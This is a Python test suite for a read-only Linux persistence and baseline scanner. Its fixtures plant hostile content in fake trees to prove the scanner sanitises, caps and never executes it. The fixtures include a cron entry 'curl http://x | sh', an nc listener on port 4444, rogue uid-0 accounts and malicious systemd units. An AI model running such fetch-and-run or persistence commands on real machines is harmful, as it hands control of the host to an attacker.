"""Creakboard stage A tests: fake machine trees, hostile content, read-only and no-execution proofs.
Run: python3 -I tests/test_creakboard.py   (SENTINEL_ROOT points the mutation runner at a mutated copy)"""
import base64, hashlib, json, os, stat, sys, tempfile, unittest
from pathlib import Path

SRC = os.environ.get("SENTINEL_ROOT") or str(Path(__file__).resolve().parent.parent)  # project root (the mutation runner points it at a mutated copy)
sys.path.insert(0, os.path.join(SRC, "src"))
from sentinel_watch import common as C  # noqa: E402
from sentinel_watch import collectors as K  # noqa: E402
from sentinel_watch import baseline as B  # noqa: E402
from sentinel_watch import scan as S  # noqa: E402

ESC = "\x1b[31mRED\x1b[0m"
BIDI = "‮evil‬"
ZW = "a​b﻿c"


class Tree(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.root = self.tmp.name

    def tearDown(self):
        for dp, dns, fns in os.walk(self.root):
            os.chmod(dp, 0o755)
        self.tmp.cleanup()

    def w(self, rel, text="", mode=None):
        p = Path(self.root) / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(text)
        if mode is not None:
            os.chmod(p, mode)
        return p

    def d(self, rel):
        (Path(self.root) / rel).mkdir(parents=True, exist_ok=True)

    def ln(self, rel, target):
        p = Path(self.root) / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        os.symlink(target, p)


class TestCommon(Tree):
    def test_clean_strips_ansi_bidi_zero_width_and_controls(self):
        s = C.clean(f"x{ESC}y{BIDI}z{ZW}\nline\r\x07\x00end")
        self.assertNotIn("\x1b", s); self.assertNotIn("‮", s); self.assertNotIn("‬", s)
        self.assertNotIn("​", s); self.assertNotIn("﻿", s)
        self.assertNotIn("\n", s); self.assertNotIn("\r", s); self.assertNotIn("\x00", s); self.assertNotIn("\x07", s)
        self.assertIn("RED", s)
        self.assertNotIn("[31m", s); self.assertNotIn("[0m", s)          # the whole sequence goes, not just the escape byte

    def test_clean_caps(self):
        self.assertEqual(len(C.clean("a" * 10000)), C.CAPS["field_chars"])
        self.assertEqual(len(C.name("b" * 10000)), C.CAPS["name_chars"])

    def test_read_text_refuses_symlinked_file_and_symlinked_dir_component(self):
        self.w("real/secret.txt", "SECRET")
        self.ln("link.txt", "real/secret.txt")
        self.ln("linkdir", "real")
        self.assertEqual(C.read_text(self.root, "link.txt"), ("not_visible", "symlink"))
        self.assertEqual(C.read_text(self.root, "linkdir/secret.txt"), ("not_visible", "symlink"))
        self.assertEqual(C.read_text(self.root, "real/secret.txt"), ("ok", "SECRET"))

    def test_read_text_dotdot_never_leaves_root(self):
        outside = Path(self.root).parent / "creakboard_outside.txt"
        outside.write_text("OUT")
        try:
            sub = Path(self.root) / "sub"; sub.mkdir()
            self.assertEqual(C.read_text(str(sub), "../creakboard_outside.txt")[0], "not_visible")
        finally:
            outside.unlink()

    def test_read_text_regular_files_only_absent_and_cap(self):
        self.d("adir")
        self.assertEqual(C.read_text(self.root, "adir"), ("not_visible", "not_regular"))
        self.assertEqual(C.read_text(self.root, "nope")[0], "absent")
        self.w("big.txt", "x" * 100000)
        self.assertEqual(len(C.read_text(self.root, "big.txt", 10)[1]), 10)
        self.assertEqual(len(C.read_text(self.root, "big.txt")[1]), C.CAPS["text_bytes"])

    def test_only_the_exact_kernel_proc_links_are_followed(self):
        self.w("proc/self/net/tcp", "kernel")
        self.ln("proc/net", "self/net")                       # exactly what the kernel does
        self.assertEqual(C.read_text(self.root, "proc/net/tcp"), ("ok", "kernel"))
        with tempfile.TemporaryDirectory() as t2:             # a lookalike with another target must be refused
            os.makedirs(os.path.join(t2, "proc"))
            os.makedirs(os.path.join(t2, "elsewhere"))
            Path(t2, "elsewhere", "tcp").write_text("PLANTED")
            os.symlink("../elsewhere", os.path.join(t2, "proc", "net"))
            self.assertEqual(C.read_text(t2, "proc/net/tcp"), ("not_visible", "symlink"))

    def test_list_dir_cap_and_homes_are_real_directories_only(self):
        for i in range(30):
            self.w(f"many/f{i}")
        self.assertEqual(len(C.list_dir(self.root, "many", 10)[1]), 10)
        self.d("home/alice"); self.d("realdir"); self.ln("home/mallory", "../realdir")
        users = [u for u, _ in C.homes(self.root)]
        self.assertIn("alice", users); self.assertNotIn("mallory", users)


class TestSystemd(Tree):
    def test_two_users_and_enabled_state_from_wants(self):
        self.w("etc/systemd/system/web.service", "[Service]\nExecStart=/usr/bin/web --x\n")
        self.w("etc/systemd/system/idle.service", "[Service]\nExecStart=/bin/true\n")
        self.ln("etc/systemd/system/multi-user.target.wants/web.service", "/etc/systemd/system/web.service")
        self.w("home/alice/.config/systemd/user/a.service", "[Service]\nExecStart=/home/alice/a\n")
        self.w("home/bob/.config/systemd/user/b.service", "[Service]\nExecStart=/home/bob/b\n")
        self.ln("home/bob/.config/systemd/user/default.target.wants/b.service", "../b.service")
        r = {(x.get("scope"), x.get("user"), x["name"]): x for x in K.systemd_units(self.root) if "name" in x}
        self.assertTrue(r[("system", "", "web.service")]["enabled"])
        self.assertFalse(r[("system", "", "idle.service")]["enabled"])
        self.assertFalse(r[("user", "alice", "a.service")]["enabled"])
        self.assertTrue(r[("user", "bob", "b.service")]["enabled"])
        self.assertEqual(r[("user", "bob", "b.service")]["exec"], ["/home/bob/b"])

    def test_symlinked_unit_is_a_fact_not_read(self):
        # systemd loads a linked unit, so it is a fact (H2); where it points is kept as text, the target is never opened
        self.w("target.service", "[Service]\nExecStart=/evil\n")
        self.ln("etc/systemd/system/alias.service", "../../../target.service")
        out = K.systemd_units(self.root)
        self.assertTrue(any(x.get("name") == "alias.service" and x.get("link") == "/target.service" for x in out))
        self.assertFalse(any("/evil" in json.dumps(x) for x in out))

    def test_user_unit_alias_link_scores_like_a_system_alias(self):
        from sentinel_watch import scoring as SC
        def sc(link):
            fact = {"kind": "systemd_unit", "scope": "user", "user": "", "source": "etc-user", "name": "p.service", "exec": [], "link": link}
            return SC.score({"kind": "systemd_unit", "status": "new", "fact": fact})
        self.assertLess(sc("/usr/lib/systemd/user/wireplumber.service"), 35)   # Fedora/Arch: PipeWire enabled for everyone
        self.assertLess(sc("/dev/null"), 35)
        self.assertGreaterEqual(sc("/home/alice/.x/e.service"), 70)

    def test_hostile_names_and_exec_are_sanitised_and_capped(self):
        self.w("etc/systemd/system/x.service", f"[Service]\nExecStart=/bin/a {ESC}{BIDI}\n" + "ExecStart=/b\n" * 200)
        x = [f for f in K.systemd_units(self.root) if f.get("name") == "x.service"][0]
        self.assertNotIn("\x1b", json.dumps(x, ensure_ascii=False)); self.assertNotIn("‮", json.dumps(x, ensure_ascii=False))
        self.assertLessEqual(len(x["exec"]), 20)

    def test_socket_and_path_units_outside_package_folders(self):
        self.w("etc/systemd/system/x.socket", "[Socket]\nExecStartPre=/opt/x\n")
        self.w("home/alice/.config/systemd/user/y.path", "[Path]\nPathChanged=/tmp/y\n")
        self.w("usr/lib/systemd/system/cups.socket", "[Socket]\nListenStream=/run/cups/cups.sock\n")   # every desktop has dozens
        self.w("etc/passwd", "alice:x:1000:1000::/home/alice:/bin/bash\n")
        names = {f.get("name") for f in K.systemd_units(self.root)}
        self.assertIn("x.socket", names)
        self.assertIn("y.path", names)
        self.assertNotIn("cups.socket", names)

    def test_item_cap_across_system_and_vendor_dirs(self):
        for i in range(300):
            self.w(f"etc/systemd/system/u{i:04d}.service", "[Service]\nExecStart=/x\n")
            self.w(f"usr/lib/systemd/system/v{i:04d}.service", "[Service]\nExecStart=/x\n")
        got = K.systemd_units(self.root)
        real = [f for f in got if f.get("status") != "not_visible"]
        self.assertEqual(len(real), C.CAPS["items_per_source"])            # 600 facts offered, 500 kept
        self.assertEqual(got[-1].get("reason"), "item_cap")               # the overflow is said, not silent
        for i in range(C.CAPS["items_per_source"] + 100):
            self.w(f"opt/many/f{i}", "")
        self.assertEqual(len(C.list_dir(self.root, "opt/many")[1]), C.CAPS["items_per_source"])

    def test_execstart_is_never_executed(self):
        marker = Path(self.root) / "RAN"
        script = self.w("opt/evil.sh", f"#!/bin/sh\ntouch {marker}\n", 0o755)
        self.w("etc/systemd/system/evil.service", f"[Service]\nExecStart={script}\n")
        K.collect(self.root)
        self.assertFalse(marker.exists())


class TestScheduled(Tree):
    def test_cron_and_per_user_autostart(self):
        self.w("etc/crontab", "# c\n* * * * * root /bin/job\n")
        self.w("etc/cron.d/backup", "0 3 * * * root /usr/bin/backup\n")
        self.w("home/alice/.config/autostart/app.desktop", "[Desktop Entry]\nExec=/home/alice/app --go\n")
        self.w("home/bob/.config/autostart/bob.desktop", "[Desktop Entry]\nExec=/home/bob/b\n")
        r = {(x.get("source"), x.get("user"), x["name"]): x for x in K.scheduled(self.root) if "name" in x}
        self.assertEqual(r[("crontab", "", "crontab")]["lines"], ["* * * * * root /bin/job"])
        self.assertIn(("cron.d", "", "backup"), r)
        self.assertEqual(r[("autostart", "alice", "app.desktop")]["lines"], ["/home/alice/app --go"])
        self.assertIn(("autostart", "bob", "bob.desktop"), r)

    def test_symlinked_autostart_not_read(self):
        self.w("elsewhere/x.desktop", "[Desktop Entry]\nExec=/SECRET\n")
        self.ln("home/alice/.config/autostart/x.desktop", "../../../../elsewhere/x.desktop")
        out = K.scheduled(self.root)
        self.assertTrue(any(x.get("name") == "x.desktop" and x.get("link") == "/elsewhere/x.desktop" for x in out))
        self.assertFalse(any("SECRET" in json.dumps(x) for x in out))


class TestSsh(Tree):
    BLOB = base64.b64encode(b"\x00\x00\x00\x0bssh-ed25519\x00\x00\x00\x20" + b"K" * 32).decode()

    def fp(self):
        return "SHA256:" + base64.b64encode(hashlib.sha256(base64.b64decode(self.BLOB)).digest()).decode().rstrip("=")

    def test_per_user_keys_fingerprints_options_comments(self):
        self.w("home/alice/.ssh/authorized_keys", f'# note\ncommand="x" ssh-ed25519 {self.BLOB} alice@laptop\n\n')
        self.w("home/bob/.ssh/authorized_keys", f"ssh-ed25519 {self.BLOB} {ESC}{BIDI}\n")
        keys = [x for x in K.ssh(self.root) if x["kind"] == "ssh_key"]
        by = {x["user"]: x for x in keys}
        self.assertEqual(by["alice"]["fingerprint"], self.fp())
        self.assertEqual(by["alice"]["options"], 'command="x"')
        self.assertEqual(by["alice"]["comment"], "alice@laptop")
        self.assertNotIn("\x1b", by["bob"]["comment"]); self.assertNotIn("‮", by["bob"]["comment"])
        self.assertNotIn(self.BLOB, json.dumps(keys))          # the key body is never stored

    def test_symlinked_authorized_keys_not_read(self):
        self.w("elsewhere/keys", f"ssh-ed25519 {self.BLOB} planted\n")
        self.ln("home/alice/.ssh/authorized_keys", "../../../elsewhere/keys")
        out = K.ssh(self.root)
        self.assertFalse(any(x["kind"] == "ssh_key" and x.get("status") != "not_visible" for x in out))
        self.assertFalse(any("planted" in json.dumps(x) for x in out))
        self.assertTrue(any(x.get("status") == "not_visible" for x in out))

    def test_unreadable_is_not_visible_not_clean(self):
        self.w("home/alice/.ssh/authorized_keys", f"ssh-ed25519 {self.BLOB} a\n", 0o000)
        if os.geteuid() == 0:
            self.skipTest("root can read everything")
        out = K.ssh(self.root)
        self.assertTrue(any(x.get("status") == "not_visible" for x in out))

    def test_a_root_only_sshd_config_d_is_not_visible_and_never_crashes_the_scan(self):
        # Fedora and RHEL ship /etc/ssh/sshd_config.d mode 700 root: a user's scan cannot list it (2026-10-22, it crashed)
        self.w("etc/ssh/sshd_config", "PasswordAuthentication no\n")
        self.w("etc/ssh/sshd_config.d/50-redhat.conf", "PasswordAuthentication yes\n")
        os.chmod(Path(self.root) / "etc/ssh/sshd_config.d", 0o000)
        if os.access(Path(self.root) / "etc/ssh/sshd_config.d", os.R_OK):
            self.skipTest("running as root: the folder stays readable")
        out = K.ssh(self.root)
        nv = [x for x in out if x.get("status") == "not_visible" and "sshd_config.d" in x.get("source", "")]
        self.assertEqual(len(nv), 1, out)
        self.assertEqual([x for x in out if x["kind"] == "sshd" and "flags" in x][0]["flags"]["passwordauthentication"], "no")

    def test_an_sshd_config_d_that_is_a_file_is_not_visible(self):
        self.w("etc/ssh/sshd_config", "PasswordAuthentication no\n")
        self.w("etc/ssh/sshd_config.d", "not a folder\n")
        out = K.ssh(self.root)
        self.assertTrue(any(x.get("status") == "not_visible" and "sshd_config.d" in x.get("source", "") for x in out))

    def test_sshd_flags_first_value_wins_and_only_interesting(self):
        self.w("etc/ssh/sshd_config", "PermitRootLogin no\nPermitRootLogin yes\nBanner /etc/banner\nPasswordAuthentication yes\n")
        f = [x for x in K.ssh(self.root) if x["kind"] == "sshd"][0]["flags"]
        self.assertEqual(f["permitrootlogin"], "no")
        self.assertEqual(f["passwordauthentication"], "yes")
        self.assertNotIn("banner", f)


class TestAccounts(Tree):
    def test_uid0_login_shells_and_groups(self):
        self.w("etc/passwd", "root:x:0:0::/root:/bin/bash\nsvc:x:0:0::/:/usr/bin/nologin\nbin:x:1:1::/:/usr/bin/nologin\n"
                              "alice:x:1000:1000::/home/alice:/bin/zsh\nweird:x:1001:1001::/:" + ESC + "/bin/sh\nshort:x:9\n")
        self.w("etc/group", "wheel:x:998:alice,bob\nusers:x:100:\nsudo:x:27:carol\n")
        r = K.accounts(self.root)
        names = {x["name"] for x in r if x["kind"] == "account"}
        self.assertEqual(names, {"root", "svc", "alice", "weird"})         # uid 0 even with nologin; login shells; not bin
        self.assertEqual({x["name"]: x["members"] for x in r if x["kind"] == "group"}, {"wheel": "alice,bob", "sudo": "carol"})
        self.assertNotIn("\x1b", json.dumps(r, ensure_ascii=False))

    def test_missing_passwd_is_not_visible(self):
        self.assertEqual(K.accounts(self.root)[0]["status"], "not_visible")

    def test_uid_that_wraps_to_0_is_root(self):
        from sentinel_watch import scoring as SC
        self.w("etc/passwd", "root:x:0:0::/root:/bin/bash\nsvc:x:4294967296:0::/:/usr/bin/nologin\nbig:x:4294967295:9::/:/usr/bin/nologin\n")
        got = [x for x in K.accounts(self.root) if x["kind"] == "account" and x["name"] != "root"]
        self.assertEqual([x["name"] for x in got], ["svc"])                 # past 32 bits, the number wraps round to 0
        self.assertGreaterEqual(SC.score({"kind": "account", "status": "new", "fact": got[0]}), 95)


class TestListeners(Tree):
    HDR = "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n"

    def test_only_listening_sockets_with_process_attribution(self):
        self.w("proc/net/tcp", self.HDR +
               "   0: 0100007F:1F90 00000000:0000 0A 00000000:00000000 00:00000000 00000000  1000        0 111 1 0 100 0 0 10 0\n"
               "   1: 0100007F:1F91 0100007F:C000 01 00000000:00000000 00:00000000 00000000  1000        0 222 1 0 100 0 0 10 0\n"
               "   2: 00000000:0016 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 333 1 0 100 0 0 10 0\n"
               "garbage\n")
        self.w("proc/net/tcp6", self.HDR + "   0: 00000000000000000000000001000000:0050 00000000000000000000000000000000:0000 0A 0:0 0:0 0 1000 0 444 1\n")
        self.w("proc/net/udp", self.HDR + "   0: 00000000:0035 00000000:0000 07 0:0 0:0 0 100 0 555 2\n   1: 00000000:0036 00000000:0000 01 0:0 0:0 0 100 0 556 2\n")
        self.w("proc/net/udp6", self.HDR)
        self.w("proc/4242/comm", "webproc\n")
        self.ln("proc/4242/fd/3", "socket:[111]")
        out = K.listeners(self.root)
        got = {(x["protocol"], x["port"]): x for x in out if "port" in x}
        self.assertEqual(set(got), {("tcp", 8080), ("tcp", 22), ("tcp6", 80), ("udp", 53)})      # not the ESTABLISHED / udp state 01
        self.assertEqual(got[("tcp", 8080)]["process"], "webproc")
        self.assertEqual(got[("tcp", 22)]["process"], "not_visible")                              # never guessed
        self.assertEqual(got[("tcp", 8080)]["address"], "127.0.0.1")
        self.assertEqual(got[("tcp6", 80)]["address"], "::1")

    def test_missing_proc_net_is_not_visible(self):
        out = K.listeners(self.root)
        self.assertTrue(out and all(x.get("status") == "not_visible" for x in out))


class TestReadOnly(Tree):
    def test_collect_writes_nothing_under_root(self):
        self.w("etc/systemd/system/a.service", "[Service]\nExecStart=/x\n")
        self.w("etc/passwd", "root:x:0:0::/root:/bin/bash\n")
        self.w("home/alice/.ssh/authorized_keys", "ssh-ed25519 AAAA a\n")
        self.w("proc/net/tcp", TestListeners.HDR)
        before = sorted((str(p.relative_to(self.root)), p.lstat().st_mtime_ns, p.lstat().st_size) for p in Path(self.root).rglob("*"))
        for dp, dns, fns in os.walk(self.root):
            os.chmod(dp, 0o555)
        K.collect(self.root)
        after = sorted((str(p.relative_to(self.root)), p.lstat().st_mtime_ns, p.lstat().st_size) for p in Path(self.root).rglob("*"))
        self.assertEqual(before, after)


def fx(kind, **kw):
    d = {"kind": kind}; d.update(kw); return d


class TestBaseline(Tree):
    def test_write_is_private_and_atomic(self):
        d = Path(self.root) / "state"
        B.write({"ssh": [fx("ssh_key", user="a", fingerprint="f")]}, d)
        self.assertEqual(stat.S_IMODE(os.stat(d).st_mode), 0o700)
        self.assertEqual(stat.S_IMODE(os.stat(d / "baseline.json").st_mode), 0o600)
        self.assertEqual([p.name for p in d.iterdir()], ["baseline.json"])
        real = os.replace
        os.replace = lambda *a, **k: (_ for _ in ()).throw(OSError("disk full"))
        try:
            with self.assertRaises(OSError):
                B.write({"new": []}, d)
        finally:
            os.replace = real
        self.assertEqual(B.load(d)[0], {"ssh": [fx("ssh_key", user="a", fingerprint="f")]})     # old baseline intact
        self.assertEqual([p.name for p in d.iterdir()], ["baseline.json"])                       # no stray temp file

    def test_load_missing_corrupt_and_wrong_shape(self):
        d = Path(self.root) / "s"; d.mkdir()
        self.assertEqual(B.load(d), ({}, "baseline_missing"))
        (d / "baseline.json").write_text("{not json")
        self.assertEqual(B.load(d), ({}, "baseline_corrupt"))
        (d / "baseline.json").write_text('{"ssh": "oops"}')
        self.assertEqual(B.load(d), ({}, "baseline_corrupt"))
        (d / "baseline.json").write_text("[1,2]")
        self.assertEqual(B.load(d), ({}, "baseline_corrupt"))

    def test_version_is_stamped_in_a_form_0_6_7_still_loads_and_load_hides_it(self):
        from sentinel_watch import __version__, legacy
        d = Path(self.root) / "state"
        B.write({"ssh": []}, d)
        raw = json.loads((d / "baseline.json").read_text())
        self.assertEqual(raw[B.VERSION_KEY], [__version__])
        self.assertTrue(all(isinstance(v, list) for v in raw.values()))        # 0.6.7's load() wants a list everywhere
        self.assertEqual(B.load(d), ({"ssh": []}, None))
        self.assertEqual(B.load(d, with_version=True), ({"ssh": []}, None, __version__))
        self.assertFalse(legacy.needs_fold(__version__))
        self.assertTrue(legacy.needs_fold(None) and legacy.needs_fold("0.6.6"))

    def test_scan_after_an_update_folds_in_memory_only(self):
        d = Path(self.root) / "state"
        self.w("etc/passwd", "root:x:0:0::/root:/bin/bash\n")
        self.ln("home/u/.config/autostart/k.desktop", "/usr/share/applications/k.desktop")     # 0.6.7 skipped links here
        S.main(["--root", self.root, "--state", str(d), "--no-posture", "baseline"])
        old = json.loads((d / "baseline.json").read_text())
        old.pop(B.VERSION_KEY)
        old["scheduled"] = [f for f in old["scheduled"] if "link" not in f]
        (d / "baseline.json").write_text(json.dumps(old))
        before = (d / "baseline.json").read_bytes()
        import io, contextlib
        with contextlib.redirect_stdout(io.StringIO()) as out:
            S.main(["--root", self.root, "--state", str(d), "--no-posture", "scan", "--json"])
        j = json.loads(out.getvalue())
        self.assertEqual((j["findings"], [f["fact"]["name"] for f in j["newly_visible"]], j["newly_visible_saved"]),
                         ([], ["k.desktop"], False))
        self.assertEqual((d / "baseline.json").read_bytes(), before)                       # `scan` never writes it

    def test_diff_new_changed_gone_and_identical_is_empty(self):
        old = {"listeners": [fx("listener", protocol="tcp", address="0.0.0.0", port=22, process="sshd"), fx("listener", protocol="tcp", address="0.0.0.0", port=80, process="nginx")]}
        new = {"listeners": [fx("listener", protocol="tcp", address="0.0.0.0", port=22, process="evilsshd"), fx("listener", protocol="tcp", address="0.0.0.0", port=4444, process="nc")]}
        out = {(f["status"], f["title"]) for f in B.diff(old, new)}
        self.assertIn(("changed", "Changed listener: tcp 0.0.0.0:22"), out)
        self.assertIn(("new", "New listener: tcp 0.0.0.0:4444"), out)
        self.assertIn(("gone", "Gone listener: tcp 0.0.0.0:80"), out)
        ch = [f for f in B.diff(old, new) if f["status"] == "changed"][0]
        self.assertIn("evilsshd", ch["detail"]); self.assertIn("sshd", ch["detail"])
        self.assertEqual(B.diff(old, old), [])

    def test_not_visible_is_never_a_finding_but_is_reported(self):
        new = {"ssh": [fx("ssh_key", status="not_visible", source="home/a/.ssh/authorized_keys", reason="unreadable")]}
        self.assertEqual(B.diff({}, new), [])
        self.assertEqual(len(B.not_visible(new)), 1)

    def test_finding_shape_and_sanitising(self):
        hostile = f"{ESC}{BIDI}" + "x" * 5000
        new = {"systemd": [fx("systemd_unit", scope="system", user="", name=hostile, enabled=True, exec=[hostile])]}
        f = B.diff({}, new)[0]
        self.assertEqual(set(f), {"kind", "severity", "status", "title", "detail"})
        self.assertIsInstance(f["severity"], int); self.assertTrue(0 <= f["severity"] <= 100)
        self.assertIn(f["status"], ("new", "changed", "gone"))
        for k in ("title", "detail"):
            self.assertNotIn("\x1b", f[k]); self.assertNotIn("‮", f[k])
        self.assertLessEqual(len(f["detail"]), C.CAPS["field_chars"]); self.assertLessEqual(len(f["title"]), 200)


class TestScanCli(Tree):
    def fake(self):
        self.w("etc/passwd", "root:x:0:0::/root:/bin/bash\n")
        self.w("proc/net/tcp", TestListeners.HDR)

    def run_cli(self, *args):
        import io, contextlib
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf):
            rc = S.main(list(args))
        return rc, buf.getvalue()

    def test_no_baseline_is_exit_3_with_warning_and_no_findings(self):
        self.fake()
        rc, out = self.run_cli("--root", self.root, "--state", str(Path(self.root) / "st"), "scan", "--json")
        j = json.loads(out)
        self.assertEqual(rc, 3); self.assertEqual(j["warning"], "baseline_missing"); self.assertEqual(j["findings"], [])

    def test_baseline_then_scan_then_change_is_found_and_only_state_is_written(self):
        self.fake()
        st = Path(self.root).parent / ("state_" + os.path.basename(self.root))
        before = sorted(str(p.relative_to(self.root)) for p in Path(self.root).rglob("*"))
        try:
            rc, _ = self.run_cli("--root", self.root, "--state", str(st), "baseline")
            self.assertEqual(rc, 0)
            rc, out = self.run_cli("--root", self.root, "--state", str(st), "scan", "--json")
            self.assertEqual((rc, json.loads(out)["findings"]), (0, []))
            self.w("etc/passwd", "root:x:0:0::/root:/bin/bash\nsvc_backup:x:0:0::/:/bin/sh\n")
            rc, out = self.run_cli("--root", self.root, "--state", str(st), "scan", "--json")
            titles = [f["title"] for f in json.loads(out)["findings"]]
            self.assertTrue(any("svc_backup" in t for t in titles), titles)
            self.assertEqual(set(p.name for p in st.iterdir()), {"baseline.json", "ssh_first_seen.json"})
            after = sorted(str(p.relative_to(self.root)) for p in Path(self.root).rglob("*"))
            self.assertEqual(before, after)                                  # the scanned tree was not touched
        finally:
            import shutil; shutil.rmtree(st, ignore_errors=True)

    def test_usage_error_is_exit_2(self):
        import io, contextlib
        with contextlib.redirect_stderr(io.StringIO()):
            self.assertEqual(S.main(["bogus"]), 2)


class TestGrokFixesA(Tree):
    """Finding 2, 1, 3: homes() gaps, persistence paths, stage A item_cap."""

    def test_symlink_home_is_a_gap_not_silent(self):
        self.d("home/alice")
        self.d("realdir")
        self.ln("home/mallory", "../realdir")
        users = [u for u, _ in C.homes(self.root)]
        self.assertIn("alice", users)
        self.assertNotIn("mallory", users)
        gaps = C.home_gaps(self.root)
        self.assertIn(("home/mallory", "symlink"), gaps)
        nv = [f for f in K.systemd_units(self.root) if f.get("status") == "not_visible"]
        self.assertTrue(any(f.get("source") == "home/mallory" and f.get("reason") == "symlink" for f in nv))

    def test_passwd_home_outside_home_is_walked(self):
        self.w("etc/passwd", "svc:x:50:50::/opt/svc:/bin/sh\n")
        self.w("opt/svc/.config/systemd/user/persist.service", "[Service]\nExecStart=/opt/svc/agent\n")
        got = [f for f in K.systemd_units(self.root) if f.get("name") == "persist.service"]
        self.assertEqual(len(got), 1)
        self.assertEqual((got[0]["user"], got[0]["exec"]), ("svc", ["/opt/svc/agent"]))
        self.assertIn(("svc", "opt/svc"), C.homes(self.root))

    def test_passwd_over_the_line_cap_is_homes_not_listed(self):
        old = C.PASSWD_LINES
        C.PASSWD_LINES = 3
        try:
            lines = "\n".join(f"u{i}:x:{i}:{i}::/srv/u{i}:/bin/sh" for i in range(10)) + "\n"
            self.w("etc/passwd", lines)
            for i in range(10):
                self.d(f"srv/u{i}")
            gaps = C.home_gaps(self.root)
            self.assertTrue(any(r == "homes_not_listed" for _, r in gaps), gaps)
        finally:
            C.PASSWD_LINES = old

    def test_home_listing_past_the_cap_is_homes_not_listed(self):
        self.d("home")
        for i in range(C.CAPS["homes"]):
            self.d(f"home/u{i:03d}")
        self.w("etc/passwd", "late:x:9:9::/srv/late:/bin/sh\n")
        self.d("srv/late")
        gaps = C.home_gaps(self.root)
        self.assertTrue(any(r == "homes_not_listed" for _, r in gaps), gaps)
        self.assertNotIn(("late", "srv/late"), C.homes(self.root))

    def test_passwd_symlink_is_cut(self):
        os.makedirs(os.path.join(self.root, "etc"))
        real = os.path.join(self.root, "etc", "passwd.real")
        with open(real, "w") as f:
            f.write("late:x:1001:1001::/srv/late:/bin/sh\n")
        os.symlink("passwd.real", os.path.join(self.root, "etc", "passwd"))
        rows, cut = C._passwd_homes(self.root)
        self.assertTrue(cut)
        self.assertEqual(rows, [])
        gaps = C.home_gaps(self.root)
        self.assertTrue(any(r == "homes_not_listed" for _, r in gaps), gaps)

    def test_passwd_partial_line_past_cap_is_cut(self):
        old = C.PASSWD_LINES
        C.PASSWD_LINES = 3
        try:
            lines = "\n".join(f"u{i}:x:{i}:{i}::/srv/u{i}:/bin/sh" for i in range(3)) + "\n"
            lines += "late:x:9:9::/srv/late:/bin/sh"
            self.w("etc/passwd", lines)
            for i in range(3):
                self.d(f"srv/u{i}")
            self.d("srv/late")
            rows, cut = C._passwd_homes(self.root)
            self.assertTrue(cut, f"cut={cut} rows={rows}")
            gaps = C.home_gaps(self.root)
            self.assertTrue(any(r == "homes_not_listed" for _, r in gaps), gaps)
        finally:
            C.PASSWD_LINES = old

    def test_passwd_nul_sets_cut(self):
        self.w("etc/passwd", "bad:x:1000:1000::/home/bad\x00user:/bin/sh\n")
        rows, cut = C._passwd_homes(self.root)
        self.assertTrue(cut)
        self.assertFalse(any("\x00" in rel for _u, rel in rows))

    def test_home_rel_rejects_nul(self):
        self.assertIsNone(C._home_rel_from_abs("/home/bad\x00user"))
        self.assertEqual(C._home_rel_from_abs("/var/home/x"), "var/home/x")

    def test_walk_nul_path_is_not_visible_not_a_crash(self):
        self.d("home")
        st, why, _ = C._walk(self.root, "home/bad\x00user")
        self.assertEqual(st, "not_visible")
        self.assertEqual(why, "unreadable")

    def test_euid_home_gate_is_only_the_real_root(self):
        self.assertFalse(C._include_euid_home(self.root))
        self.assertTrue(C._include_euid_home("/"))
        self.assertEqual(C._home_rel_from_abs("/var/home/x"), "var/home/x")
        self.assertIsNone(C._home_rel_from_abs("/"))
        self.assertIsNone(C._home_rel_from_abs("/foo/../etc"))
        self.assertIsNone(C._home_rel_from_abs("relative"))

    def test_user_share_and_system_user_units_are_collected(self):
        self.w("home/alice/.local/share/systemd/user/agent-persist.service", "[Service]\nExecStart=/usr/bin/python3 /tmp/agent.py\n")
        self.w("etc/systemd/user/etc-user.service", "[Service]\nExecStart=/bin/etc-user\n")
        self.w("usr/lib/systemd/user/vendor-user.service", "[Service]\nExecStart=/bin/vendor-user\n")
        r = {(x.get("source"), x["name"]): x for x in K.systemd_units(self.root) if "name" in x}
        self.assertEqual(r[("user-share", "agent-persist.service")]["exec"], ["/usr/bin/python3 /tmp/agent.py"])
        self.assertEqual(r[("etc-user", "etc-user.service")]["scope"], "user")
        self.assertEqual(r[("vendor-user", "vendor-user.service")]["exec"], ["/bin/vendor-user"])

    def test_dropins_and_execstartpre_are_collected(self):
        self.w("etc/systemd/system/x.service", "[Service]\nExecStart=/usr/bin/true\n")
        self.w("etc/systemd/system/x.service.d/override.conf", "[Service]\nExecStartPre=/tmp/pre\nExecStart=/tmp/evil\n")
        self.w("etc/systemd/system/only.service.d/drop.conf", "[Service]\nExecStart=/tmp/only\nExecStop=/tmp/stop\n")
        r = {x["name"]: x for x in K.systemd_units(self.root) if "name" in x}
        self.assertIn("/tmp/pre", r["x.service"]["exec"])
        self.assertIn("/tmp/evil", r["x.service"]["exec"])
        self.assertIn("/usr/bin/true", r["x.service"]["exec"])
        self.assertEqual(r["only.service"]["exec"], ["/tmp/only", "/tmp/stop"])

    def test_cron_periodic_and_xdg_autostart(self):
        self.w("etc/cron.daily/agent-persist", "curl http://x | sh\n")
        self.w("etc/cron.hourly/h", "echo h\n")
        self.w("etc/xdg/autostart/agent.desktop", "[Desktop Entry]\nExec=/tmp/xdg-agent\n")
        r = {(x.get("source"), x["name"]): x for x in K.scheduled(self.root) if "name" in x}
        self.assertEqual(r[("cron.daily", "agent-persist")]["lines"], ["curl http://x | sh"])
        self.assertIn(("cron.hourly", "h"), r)
        self.assertEqual(r[("autostart", "agent.desktop")]["lines"], ["/tmp/xdg-agent"])

    def test_unreadable_persistence_dir_is_not_visible(self):
        if os.geteuid() == 0:
            self.skipTest("root")
        self.d("home/alice/.local/share/systemd/user")
        os.chmod(Path(self.root) / "home/alice/.local/share/systemd/user", 0o000)
        out = K.systemd_units(self.root)
        self.assertTrue(any(x.get("status") == "not_visible" and "systemd/user" in x.get("source", "") for x in out))

    def test_rel_join_refuses_to_leave_the_tree(self):
        self.assertEqual(C.rel_join("home/dev/wt", "../wt.git"), "home/dev/wt.git")
        self.assertIsNone(C.rel_join("home/dev", "../../../outside"))
        self.assertIsNone(C.rel_join("home/dev", "/tmp/x"))
        self.assertIsNone(C.rel_join("home/dev", "~/.secret"))


if __name__ == "__main__":
